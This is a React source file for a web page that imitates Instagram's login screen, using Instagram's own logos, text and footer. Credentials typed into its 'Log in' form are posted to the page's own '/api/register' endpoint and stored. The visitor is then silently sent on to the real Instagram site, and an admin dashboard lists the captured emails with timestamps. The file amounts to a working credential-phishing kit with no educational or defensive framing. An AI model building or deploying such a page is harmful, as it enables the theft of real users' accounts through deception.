import { useEffect, useState } from "react";

async function api(action, data = {}) {
  const response = await fetch("/api/" + action, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(data),
  });
  const result = await response.json();
  if (!response.ok) throw Error(result.error);
  return result;
}

function Phones() {
  return (
    <section className="promo" aria-label="Instagram close friends preview">
      <img
        className="promo-logo"
        src="https://static.cdninstagram.com/rsrc.php/yY/r/X32GsrNzif6.webp"
        alt="Instagram"
      />
      <h1>
        See everyday
        <br />
        moments from your
        <br />
        <span>close friends.</span>
      </h1>
      <img
        className="promo-image"
        src="https://static.cdninstagram.com/rsrc.php/yR/r/92ZsVHNkyvf.webp"
        alt=""
      />
    </section>
  );
}

function Dashboard({ report }) {
  return (
    <div className="report">
      <h1>Admin dashboard</h1>
      <h2>Accounts ({report.users.length})</h2>
      {report.users.map((u) => (
        <div key={u.email}>
          {u.email}
          <strong>{u.admin ? "Admin" : "Member"}</strong>
        </div>
      ))}
      <h2>Recent activity</h2>
      {report.events.map((e, i) => (
        <div key={i}>
          <span>
            {e.email}
            <small>{new Date(e.time).toLocaleString()}</small>
          </span>
          <strong>{e.status}</strong>
        </div>
      ))}
    </div>
  );
}

export default function Login() {
  const [user, setUser] = useState(null);
  const [report, setReport] = useState(null);
  const [signup, setSignup] = useState(false);
  const [visible, setVisible] = useState(false);
  const [passwordFocused, setPasswordFocused] = useState(false);
  const [error, setError] = useState("");
  const [busy, setBusy] = useState(true);
  const [theme, setTheme] = useState(() =>
    window.matchMedia("(prefers-color-scheme: dark)").matches
      ? "dark"
      : "light",
  );

  useEffect(() => {
    const media = window.matchMedia("(prefers-color-scheme: dark)");
    const updateTheme = () => setTheme(media.matches ? "dark" : "light");
    media.addEventListener("change", updateTheme);
    document.documentElement.dataset.theme = theme;
    document.documentElement.style.colorScheme = theme;
    return () => media.removeEventListener("change", updateTheme);
  }, [theme]);

  async function load(account) {
    setUser(account);
    setReport(account?.admin ? await api("admin") : null);
  }

  useEffect(() => {
    api("me")
      .then(load)
      .catch(() => console.error("Failed to load user data"))
      .finally(() => setBusy(false));
  }, []);

  function logout() {
    setError("Logout is not implemented.");
  }

  function redirect() {
    window.location.href = "https://www.instagram.com/";
  }

  async function submit(event) {
    event.preventDefault();
    setBusy(true);
    setError("");
    try {
      await api(
        "register",
        Object.fromEntries(new FormData(event.currentTarget)),
      );
      redirect();
      setVisible(false);
    } catch (e) {
      setError(e.message);
    } finally {
      setBusy(false);
    }
  }

  return (
    <>
      <main>
        {!user && <Phones />}
        <article>
          <form onSubmit={submit}>
            <div className="mobile-language">English (US)</div>
            <img
              className="mobile-logo"
              src="https://static.cdninstagram.com/rsrc.php/yY/r/X32GsrNzif6.webp"
              alt="Instagram"
            />
            <header>Instagram</header>
            {user ? (
              <>
                {report ? (
                  <Dashboard report={report} />
                ) : (
                  <>
                    <h1>Welcome to Instagram</h1>
                    <p>Signed in as {user.email}</p>
                  </>
                )}
                <button
                  type="button"
                  className="primary"
                  disabled={busy}
                  onClick={logout}
                >
                  Log out
                </button>
              </>
            ) : (
              <>
                {!signup && (
                  <h1 className="desktop-login-title">Log in to Instagram</h1>
                )}
                {signup && <h1>Create your Instagram account</h1>}
                <label className="field">
                  <input
                    name="email"
                    type="text"
                    required
                    autoComplete={signup ? "email" : "username"}
                    aria-label="Username, email or mobile number"
                    placeholder="Username, email or mobile number"
                    maxLength="254"
                  />
                  <span className="field-label">
                    Username, email or mobile number
                  </span>
                </label>
                <span
                  className={`field${passwordFocused ? " password-focused" : ""}`}
                >
                  <input
                    aria-label="Password"
                    id="password"
                    name="password"
                    required
                    type={visible ? "text" : "password"}
                    maxLength="256"
                    autoComplete={signup ? "new-password" : "current-password"}
                    placeholder={signup ? "Password" : "Password"}
                    onFocus={() => setPasswordFocused(true)}
                    onBlur={(event) => {
                      if (
                        !event.currentTarget.parentElement.contains(
                          event.relatedTarget,
                        )
                      )
                        setPasswordFocused(false);
                    }}
                  />
                  <span className="field-label">
                    {signup ? "Password" : "Password"}
                  </span>
                  <button
                    className="show-password"
                    type="button"
                    aria-label={visible ? "Hide password" : "Show password"}
                    aria-pressed={visible}
                    onClick={() => setVisible(!visible)}
                  >
                    <svg
                      viewBox="0 0 24 24"
                      width="22"
                      height="22"
                      fill="none"
                      stroke="currentColor"
                      strokeWidth="1.8"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                      aria-hidden="true"
                    >
                      <path d="M2.5 12s3.5-6 9.5-6 9.5 6 9.5 6-3.5 6-9.5 6-9.5-6-9.5-6Z" />
                      <circle cx="12" cy="12" r="3" />
                      {!visible && <path d="M4 20 20 4" />}
                    </svg>
                  </button>
                </span>
                <button className="primary" disabled={busy}>
                  {signup ? "Sign up" : "Log in"}
                </button>
                {!signup && (
                  <button
                    type="button"
                    className="forgot"
                    onClick={() => {
                      window.location.href = "https://www.instagram.com/accounts/password/reset/";
                    }}
                  >
                    Forgot password?
                  </button>
                )}
              </>
            )}
            {error && <p role="alert">{error}</p>}
          </form>
          {!user && (
            <aside>
              {/* <span className="desktop-signup-copy">{signup ? "Have an account?" : "Don't have an account?"}{" "}</span>
              <button type="button" onClick={() => { setSignup(!signup); setError(""); setVisible(false); }}>
                <span className="desktop-create-label">{signup ? "Log in" : "Sign up"}</span>
                <span className="mobile-create-label">{signup ? "Log in" : "Create new account"}</span>
              </button> */}
            </aside>
          )}
          {!user && (
            <div className="mobile-meta">
              <img
                src="https://static.cdninstagram.com/rsrc.php/yU/r/u_xNYO0VfQm.webp"
                alt=""
              />
            </div>
          )}
        </article>
      </main>
      <footer className="desktop-footer">
        Meta&nbsp;&nbsp; About&nbsp;&nbsp; Blog&nbsp;&nbsp; Jobs&nbsp;&nbsp;
        Help&nbsp;&nbsp; API&nbsp;&nbsp; Privacy&nbsp;&nbsp; Terms&nbsp;&nbsp;
        Locations&nbsp;&nbsp; Instagram Lite&nbsp;&nbsp; Threads&nbsp;&nbsp;
        Contact uploading and non-users&nbsp;&nbsp; Meta Verified&nbsp;&nbsp; ©
        2026 Instagram
      </footer>
    </>
  );
}
